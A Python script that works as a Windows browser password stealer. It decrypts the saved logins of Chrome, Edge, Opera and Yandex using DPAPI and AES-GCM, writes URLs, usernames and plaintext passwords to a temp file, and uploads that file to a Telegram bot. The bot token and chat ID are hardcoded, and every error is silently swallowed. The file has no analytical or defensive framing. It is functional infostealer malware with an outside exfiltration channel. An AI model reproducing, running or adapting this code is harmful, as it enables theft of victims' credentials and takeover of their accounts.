import os, json, base64, sqlite3, shutil, tempfile, requests
import win32crypt
from Crypto.Cipher import AES

TOKEN = "9139137219:AAGbYoH048TAS7kdwTBnDaOSGBJFXjGQkow"
CHAT_ID = "6967502281"

def get_key(state_path):
    with open(state_path, "r", encoding="utf-8") as f:
        ls = json.load(f)
    if "os_crypt" not in ls or "encrypted_key" not in ls["os_crypt"]:
        return None
    try:
        enc = base64.b64decode(ls["os_crypt"]["encrypted_key"])[5:]
        return win32crypt.CryptUnprotectData(enc, None, None, None, 0)[1]
    except Exception:
        return None

def dec(enc, key):
    try:
        iv, payload = enc[3:15], enc[15:]
        return AES.new(key, AES.MODE_GCM, iv).decrypt(payload)[:-16].decode("utf-8", errors="ignore")
    except Exception:
        return "<fail>"

def grab_passwords():
    local = os.environ["LOCALAPPDATA"]
    browsers = {
        "Chrome": os.path.join(local, "Google", "Chrome", "User Data"),
        "Edge": os.path.join(local, "Microsoft", "Edge", "User Data"),
        "Opera": os.path.join(local, "Opera Software", "Opera Stable"),
        "Yandex": os.path.join(local, "Yandex", "YandexBrowser", "User Data")
    }
    out = []
    for b_name, b_path in browsers.items():
        state = os.path.join(b_path, "Local State")
        if not os.path.exists(state):
            continue
        key = get_key(state)
        if not key:
            continue
        for folder in os.listdir(b_path):
            if folder == "Local State" or not os.path.isdir(os.path.join(b_path, folder)):
                continue
            db = os.path.join(b_path, folder, "Login Data")
            if not os.path.exists(db):
                continue
            tmp = os.path.join(tempfile.gettempdir(), f"_{folder}.db")
            try:
                shutil.copy2(db, tmp)
                con = sqlite3.connect(tmp)
                cur = con.cursor()
                cur.execute("SELECT origin_url, username_value, password_value FROM logins")
                for url, user, enc in cur.fetchall():
                    if enc:
                        out.append(f"[{b_name}] {url} | {user} | {dec(enc, key)}")
                con.close()
                os.remove(tmp)
            except:
                pass
    if not out:
        return "Паролей не найдено."
    return "\n".join(out)

def send_file(path, name):
    try:
        with open(path, "rb") as f:
            requests.post(f"https://api.telegram.org/bot{TOKEN}/sendDocument", 
                          data={"chat_id": CHAT_ID}, files={"document": (name, f)}, timeout=60)
    except Exception:
        pass

def main():
    data = grab_passwords()
    p = os.path.join(tempfile.gettempdir(), "pass.txt")
    open(p, "w", encoding="utf-8").write(data)
    send_file(p, "passwords.txt")

if __name__ == "__main__":
    main()
